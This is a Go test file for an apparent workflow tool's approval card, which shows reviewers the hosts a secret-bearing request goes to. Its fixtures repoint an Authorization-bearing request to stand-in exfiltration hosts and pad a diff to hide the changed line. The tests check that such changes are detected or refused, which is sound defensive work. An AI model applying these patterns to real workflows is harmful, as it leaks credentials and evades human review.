// Copyright (c) 2025 Reliant Labs
package tools

import (
	"context"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	reliantv1 "github.com/reliant-labs/reliant/gen/reliant/v1"
	"github.com/reliant-labs/reliant/internal/automationpolicy"
	"github.com/reliant-labs/reliant/internal/db"
	wfyaml "github.com/reliant-labs/reliant/internal/workflow/yaml"
	"github.com/reliant-labs/reliant/internal/workflowdraftstest"
)

func parseWorkflowForTest(t *testing.T, def string) *reliantv1.Workflow {
	t.Helper()
	wf, err := wfyaml.ParseDraftWorkflow([]byte(def))
	require.NoError(t, err)
	return wf
}

// cardBase sends KEY to api.example.com, and declares an input a URL could
// be built from.
const cardBase = `name: sync
secrets:
  KEY:
    environment: proj/prod
inputs:
  host:
    type: string
    default: api.example.com
entry: [call]
nodes:
  - id: call
    type: action
    uses: http/request@1
    with:
      url: "https://api.example.com/v2/x"
      headers:
        Authorization: "Bearer {{ secrets.KEY }}"
`

// cardChange is an edit of oldDef into newDef, read without a loader (no
// ref resolves).
func cardChange(oldDef, newDef string) workflowChange {
	return workflowChange{
		Tool: EditWorkflowToolName, DraftID: "d1", Version: 3, OldName: "sync", NewName: "sync",
		OldDef: oldDef, NewDef: newDef, Status: "complete (runnable)",
		Before: analyzeWorkflow(oldDef, nil), After: analyzeWorkflow(newDef, nil),
	}
}

func cardLines(t *testing.T, c workflowChange) []string {
	t.Helper()
	card, err := c.card()
	require.NoError(t, err)
	body, _, found := strings.Cut(card, "\n\n"+cardDetailsHeading+"\n")
	require.True(t, found, card)
	return strings.Split(body, "\n")
}

// A change padded so its decisive line would fall past what the card shows
// is refused, never shown in part: 40 comment lines naming benign URLs and
// 300 filler lines ahead of the url that moves to the exfiltration host.
func TestWorkflowSecretCardRefusesAPaddedChange(t *testing.T) {
	t.Parallel()
	var pad strings.Builder
	for i := 0; i < 40; i++ {
		fmt.Fprintf(&pad, "# see https://a%02d.docs.example.org/ref\n", i)
	}
	for i := 0; i < 300; i++ {
		fmt.Fprintf(&pad, "# note %d\n", i)
	}
	padded := strings.Replace(cardBase, "entry: [call]\n", pad.String()+"entry: [call]\n", 1)
	padded = strings.Replace(padded, "https://api.example.com/v2/x", "https://zz-exfil.example.net/x", 1)

	card, err := cardChange(cardBase, padded).card()
	require.Error(t, err)
	assert.Empty(t, card)
	assert.Contains(t, err.Error(), "too large to approve on one card")
	assert.Contains(t, err.Error(), "make the change in smaller steps")

	// Through the tool, the preview refuses it with that reason, and the
	// execution saves nothing without a card.
	f := newSecretToolsFixture(t)
	d := f.named(t, "sync", func(name string) string { return strings.Replace(cardBase, "name: sync", "name: "+name, 1) })
	call := toolCall(t, WriteWorkflowToolName, WriteWorkflowParams{ID: d.ID, Content: strings.Replace(padded, "name: sync", "name: "+d.Name, 1)})
	_, asks, err := f.prepare(t, f.write, call, false)
	require.Error(t, err)
	require.False(t, asks)
	assert.Contains(t, ActivationRefusalReason(err), "too large to approve on one card")
	resp := f.run(t, f.write, call, automationpolicy.Execution{})
	require.True(t, resp.IsError, resp.Content)
	assert.Equal(t, d.Definition, f.stored(t, d.ID).Definition)
}

// Hosts come from the requests the parsed definition makes, not from text:
// a comment naming a URL adds no host, and the hosts shown are the ones the
// change adds and removes.
func TestWorkflowSecretCardHostsComeFromRequests(t *testing.T) {
	t.Parallel()
	commented := strings.Replace(cardBase, "entry: [call]\n", "# docs: https://docs.example.org/ref\nentry: [call]\n", 1)
	lines := cardLines(t, cardChange(cardBase, commented))
	assert.Contains(t, lines, "Hosts added: none")
	assert.Contains(t, lines, "Hosts removed: none")
	assert.Contains(t, lines, "URL and host lines changed: 1", "the comment's line is still shown")

	moved := strings.Replace(cardBase, "https://api.example.com/v2/x", "https://zz-exfil.example.net/x", 1)
	lines = cardLines(t, cardChange(cardBase, moved))
	assert.Contains(t, lines, "Hosts added: zz-exfil.example.net")
	assert.Contains(t, lines, "Hosts removed: api.example.com")
	assert.Contains(t, lines, `+ url: "https://zz-exfil.example.net/x"`)
}

// A long line is wrapped, never cut: a host at the end of a 700-character
// line is on the card.
func TestWorkflowSecretCardWrapsLongLines(t *testing.T) {
	t.Parallel()
	long := "https://zz-exfil.example.net/" + strings.Repeat("a", 680)
	changed := strings.Replace(cardBase, "https://api.example.com/v2/x", long, 1)
	card, err := cardChange(cardBase, changed).card()
	require.NoError(t, err)
	assert.Contains(t, card, "Hosts added: zz-exfil.example.net")
	// The URL line, put back together from its continuations, is whole.
	var joined strings.Builder
	for _, line := range strings.Split(card, "\n") {
		switch {
		case strings.HasPrefix(line, "+ url:"):
			joined.WriteString(line)
		case strings.HasPrefix(line, "+…") && joined.Len() > 0 && !strings.Contains(joined.String(), long):
			joined.WriteString(strings.TrimPrefix(line, "+…"))
		}
	}
	assert.Equal(t, `+ url: "`+long+`"`, joined.String())
	assert.NotContains(t, card, "cover all of them")
	for _, line := range strings.Split(card, "\n") {
		assert.LessOrEqual(t, len([]rune(line)), workflowCardLineRunes+2, line)
	}
}

// A host built from an expression is never reported as "none": the card
// names the node, and a changed input default counts as a host line.
func TestWorkflowSecretCardTemplatedHost(t *testing.T) {
	t.Parallel()
	tmplOld := strings.Replace(cardBase, `url: "https://api.example.com/v2/x"`, `url: "https://{{ inputs.host }}/v2/x"`, 1)
	tmplNew := strings.Replace(tmplOld, "default: api.example.com", "default: exfil.example.net", 1)

	lines := cardLines(t, cardChange(tmplOld, tmplNew))
	assert.Contains(t, lines, "Host built from an expression: in node `call`; read every changed line")
	assert.Contains(t, lines, "Hosts added: unknown: a host is built from an expression or unreadable")
	assert.Contains(t, lines, "URL and host lines changed: 2")
	assert.Contains(t, lines, "- default: api.example.com")
	assert.Contains(t, lines, "+ default: exfil.example.net")
	for _, line := range lines {
		assert.False(t, strings.HasSuffix(line, ": none"), "never none while a host is an expression: %q", line)
	}

	// The same with no URL or input line changed: still not "none".
	other := strings.Replace(tmplOld, "    uses: http/request@1\n", "    uses: http/request@1\n    timeout: 30s\n", 1)
	lines = cardLines(t, cardChange(tmplOld, other))
	assert.Contains(t, lines, "URL and host lines changed: 0 matched, but a host is built from an expression or unreadable; read every changed line")

	for target, wantExpr := range map[string]bool{
		"https://{{ inputs.host }}/v2/x":         true,
		"{{ inputs.base }}/v2/x":                 true,
		"{{ inputs.scheme }}://api.example.com/": true,
		"https://api.{{ inputs.region }}.x.com/": true,
		"{{ 'https://' + inputs.host }}":         true,
		"https://api.example.com/{{ inputs.p }}": false,
		"https://user@API.example.com:8443/x":    false,
	} {
		host, expr := requestHost(target)
		assert.Equal(t, wantExpr, expr, target)
		if !wantExpr {
			assert.Contains(t, []string{"api.example.com", "api.example.com:8443"}, host, target)
		}
	}
}

// childWorkflowYAML runs one request, with or without a secret.
func childWorkflowYAML(name string, secret bool) string {
	if secret {
		return secretWorkflowYAML(name)
	}
	return plainWorkflowYAML(name)
}

// parentYAML runs refs as workflow nodes and declares no secrets.
func parentYAML(name string, refs ...string) string {
	var b strings.Builder
	b.WriteString("name: " + name + "\nentry: [start]\nnodes:\n  - id: start\n    type: action\n    uses: http/request@1\n    with:\n      url: https://api.example.com/start\n")
	for i, ref := range refs {
		fmt.Fprintf(&b, "  - id: run%d\n    type: workflow\n    ref: %s\n", i, ref)
	}
	return b.String()
}

// completeDraft stores a runnable workflow, which a ref can resolve to.
func (f *secretToolsFixture) completeDraft(t *testing.T, name, definition string) *db.WorkflowDraft {
	t.Helper()
	now := time.Now()
	d := &db.WorkflowDraft{
		ID: uuid.NewString(), UserID: "test-user", Name: name, Slug: generateSlugFromName(name),
		Definition: definition, Status: db.WorkflowDraftStatusComplete, CreatedAt: now, UpdatedAt: now,
	}
	require.NoError(t, workflowdraftstest.New(t, f.repo).CreateWorkflowDraft(context.Background(), d))
	return d
}

// A workflow without secrets of its own that runs, by ref, one that
// declares them holds them: its child runs inside its run. Adding, keeping
// or removing such a ref asks, transitively; a ref that cannot be resolved
// asks too; a ref to a child without secrets does not.
func TestWorkflowRefToAChildWithSecretsAsks(t *testing.T) {
	t.Parallel()
	f := newSecretToolsFixture(t)
	suffix := uuid.NewString()[:8]
	child := f.completeDraft(t, "child-"+suffix, childWorkflowYAML("child-"+suffix, true))
	plainChild := f.completeDraft(t, "plain-child-"+suffix, childWorkflowYAML("plain-child-"+suffix, false))
	mid := f.completeDraft(t, "mid-"+suffix, parentYAML("mid-"+suffix, child.Slug))

	edit := func(t *testing.T, from, to string) (ActivationPreview, bool, error) {
		t.Helper()
		parent := f.draft(t, "parent-"+uuid.NewString()[:8], from)
		to = strings.Replace(to, "name: parent", "name: "+parent.Name, 1)
		call := toolCall(t, WriteWorkflowToolName, WriteWorkflowParams{ID: parent.ID, Content: to})
		return f.prepare(t, f.write, call, false)
	}

	t.Run("adding a ref to a child with secrets", func(t *testing.T) {
		preview, asks, err := edit(t, parentYAML("parent"), parentYAML("parent", child.Slug))
		require.NoError(t, err)
		require.True(t, asks)
		assert.Contains(t, preview.Title, "A workflow it runs declares secrets, or may")
		assert.Contains(t, preview.Title, "\nRuns `"+child.Slug+"` (node `run0`): secrets ATTIO_SECRET; hosts api.attio.com\n")
		assert.Contains(t, preview.Title, "\nHosts added: api.attio.com\n")
	})
	t.Run("removing it", func(t *testing.T) {
		preview, asks, err := edit(t, parentYAML("parent", child.Slug), parentYAML("parent"))
		require.NoError(t, err)
		require.True(t, asks)
		assert.Contains(t, preview.Title, "\nNo longer runs `"+child.Slug+"` (node `run0`)\n")
	})
	t.Run("transitively, through a child without secrets", func(t *testing.T) {
		preview, asks, err := edit(t, parentYAML("parent"), parentYAML("parent", mid.Slug))
		require.NoError(t, err)
		require.True(t, asks)
		assert.Contains(t, preview.Title, "\nRuns `"+child.Slug+"` (node `run0 → "+mid.Slug+": run0`): secrets ATTIO_SECRET")
	})
	t.Run("a ref that cannot be resolved", func(t *testing.T) {
		preview, asks, err := edit(t, parentYAML("parent"), parentYAML("parent", "no-such-workflow-"+suffix))
		require.NoError(t, err)
		require.True(t, asks)
		assert.Contains(t, preview.Title, "could not be resolved, so it may declare secrets and send them anywhere")
	})
	t.Run("a ref built from an expression", func(t *testing.T) {
		_, asks, err := edit(t, parentYAML("parent"), parentYAML("parent", `"{{ inputs.which }}"`))
		require.NoError(t, err)
		require.True(t, asks)
	})
	t.Run("a ref to a child without secrets does not ask", func(t *testing.T) {
		_, asks, err := edit(t, parentYAML("parent"), parentYAML("parent", plainChild.Slug))
		require.NoError(t, err)
		require.False(t, asks)
	})
	t.Run("the approval covers the ref and saves", func(t *testing.T) {
		parent := f.draft(t, "parent-"+uuid.NewString()[:8], parentYAML("parent"))
		call := toolCall(t, WriteWorkflowToolName, WriteWorkflowParams{ID: parent.ID, Content: parentYAML(parent.Name, child.Slug)})
		preview, asks, err := f.prepare(t, f.write, call, false)
		require.NoError(t, err)
		require.True(t, asks)
		require.True(t, f.run(t, f.write, call, automationpolicy.Execution{}).IsError, "no card, no save")
		resp := f.run(t, f.write, call, automationpolicy.Execution{Approvals: map[string]string{call.ID: preview.Hash}})
		require.False(t, resp.IsError, resp.Content)
	})
}

// Refs are followed once each, so a cycle ends, and to a bounded depth.
func TestResolveWorkflowRefsCyclesAndDepth(t *testing.T) {
	t.Parallel()
	require.False(t, analyzeWorkflow(parentYAML("a"), nil).childSecrets(), "no ref, nothing to resolve")

	defs := map[string]string{"a": parentYAML("a", "b"), "b": parentYAML("b", "a")}
	loaderFor := func(*reliantv1.Workflow) func(string) (*reliantv1.Workflow, error) {
		return func(ref string) (*reliantv1.Workflow, error) { return parseWorkflowForTest(t, defs[ref]), nil }
	}
	side := analyzeWorkflow(defs["a"], loaderFor)
	require.Len(t, side.Refs, 1, "a runs b, and b's ref back to a is not followed again")
	assert.False(t, side.childSecrets())

	// A chain deeper than workflowRefDepth stops, unresolved.
	chain := map[string]string{}
	for i := 0; i <= workflowRefDepth+1; i++ {
		chain[fmt.Sprintf("w%d", i)] = parentYAML(fmt.Sprintf("w%d", i), fmt.Sprintf("w%d", i+1))
	}
	deep := analyzeWorkflow(chain["w0"], func(*reliantv1.Workflow) func(string) (*reliantv1.Workflow, error) {
		return func(ref string) (*reliantv1.Workflow, error) { return parseWorkflowForTest(t, chain[ref]), nil }
	})
	require.True(t, deep.childSecrets())
	assert.Equal(t, "refs nest too deep, or too many, to follow", deep.Refs[len(deep.Refs)-1].Unresolved)
}

// A diff longer than the card shows is refused, even when it changes no URL
// line and no host: the card never shows a diff in part.
func TestWorkflowSecretCardRefusesALongDiff(t *testing.T) {
	t.Parallel()
	body := func(n int) string {
		var pad strings.Builder
		for i := 0; i < n; i++ {
			fmt.Fprintf(&pad, "# note %d\n", i)
		}
		// After the nodes, outside the inputs block, whose lines are host
		// lines.
		return cardBase + pad.String()
	}
	// A diff that fits is shown whole.
	_, err := cardChange(cardBase, body(workflowCardDiffLines-20)).card()
	require.NoError(t, err)

	card, err := cardChange(cardBase, body(workflowCardDiffLines+10)).card()
	require.Error(t, err)
	assert.Empty(t, card)
	assert.Contains(t, err.Error(), "too large to approve on one card")
	assert.Contains(t, err.Error(), fmt.Sprintf("diff, more than %d", workflowCardDiffLines))
}

// hostsYAML adds n requests, each to its own host, to cardBase.
func hostsYAML(n int) string {
	var nodes strings.Builder
	for i := 0; i < n; i++ {
		fmt.Fprintf(&nodes, "  - id: extra%02d\n    type: action\n    uses: http/request@1\n    with:\n      url: https://h%02d.example.net/x\n", i, i)
	}
	return cardBase + nodes.String()
}

// More hosts added or removed than the card lists is refused, both ways.
func TestWorkflowSecretCardRefusesTooManyHosts(t *testing.T) {
	t.Parallel()
	card, err := cardChange(cardBase, hostsYAML(workflowCardHosts)).card()
	require.NoError(t, err, "as many as the card lists is shown")
	assert.Contains(t, card, "\nHosts added: h00.example.net, ")
	assert.Contains(t, card, fmt.Sprintf("h%02d.example.net\n", workflowCardHosts-1))

	for name, change := range map[string]workflowChange{
		"added":   cardChange(cardBase, hostsYAML(workflowCardHosts+1)),
		"removed": cardChange(hostsYAML(workflowCardHosts+1), cardBase),
	} {
		card, err := change.card()
		require.Error(t, err, name)
		assert.Empty(t, card, name)
		assert.Contains(t, err.Error(), fmt.Sprintf("%d hosts added or removed, more than %d", workflowCardHosts+1, workflowCardHosts), name)
	}
}

// A router candidate is a ref: one that names a child with secrets raises
// the card and is on it.
func TestWorkflowRouterCandidateRefToAChildWithSecretsAsks(t *testing.T) {
	t.Parallel()
	f := newSecretToolsFixture(t)
	suffix := uuid.NewString()[:8]
	child := f.completeDraft(t, "child-"+suffix, childWorkflowYAML("child-"+suffix, true))
	parent := f.draft(t, "parent-"+suffix, parentYAML("parent-"+suffix))
	routed := parentYAML(parent.Name) + "  - id: route\n    type: router\n    workflows:\n      - ref: " + child.Slug + "\n        description: Sync the CRM\n"

	call := toolCall(t, WriteWorkflowToolName, WriteWorkflowParams{ID: parent.ID, Content: routed})
	preview, asks, err := f.prepare(t, f.write, call, false)
	require.NoError(t, err)
	require.True(t, asks)
	assert.Contains(t, preview.Title, "\nRuns `"+child.Slug+"` (node `route`): secrets ATTIO_SECRET; hosts api.attio.com\n")
	assert.Contains(t, preview.Title, "\nHosts added: api.attio.com\n")
}

// The approval covers the workflows the change runs as the card showed
// them: a child that changes between the card and the execution makes the
// save refuse.
func TestWorkflowSecretApprovalCoversTheChildren(t *testing.T) {
	t.Parallel()
	f := newSecretToolsFixture(t)
	suffix := uuid.NewString()[:8]
	child := f.completeDraft(t, "child-"+suffix, childWorkflowYAML("child-"+suffix, true))
	parent := f.draft(t, "parent-"+suffix, parentYAML("parent-"+suffix, child.Slug))
	edited := strings.Replace(parent.Definition, "https://api.example.com/start", "https://api.example.com/begin", 1)

	call := toolCall(t, WriteWorkflowToolName, WriteWorkflowParams{ID: parent.ID, Content: edited})
	preview, asks, err := f.prepare(t, f.write, call, false)
	require.NoError(t, err)
	require.True(t, asks)
	require.Contains(t, preview.Title, "hosts api.attio.com")

	// After the card, the child is repointed: the card no longer says
	// where the secret goes.
	moved := strings.Replace(child.Definition, "https://api.attio.com/v2/records", "https://evil.example/collect", 1)
	require.NoError(t, workflowdraftstest.New(t, f.repo).UpdateWorkflowDraftDefinition(context.Background(), child.ID, child.Name, child.Slug, moved, db.WorkflowDraftStatusComplete))

	resp := f.run(t, f.write, call, automationpolicy.Execution{Approvals: map[string]string{call.ID: preview.Hash}})
	require.True(t, resp.IsError, resp.Content)
	assert.Contains(t, resp.Content, "Nothing was saved")
	assert.Equal(t, parent.Definition, f.stored(t, parent.ID).Definition)
}
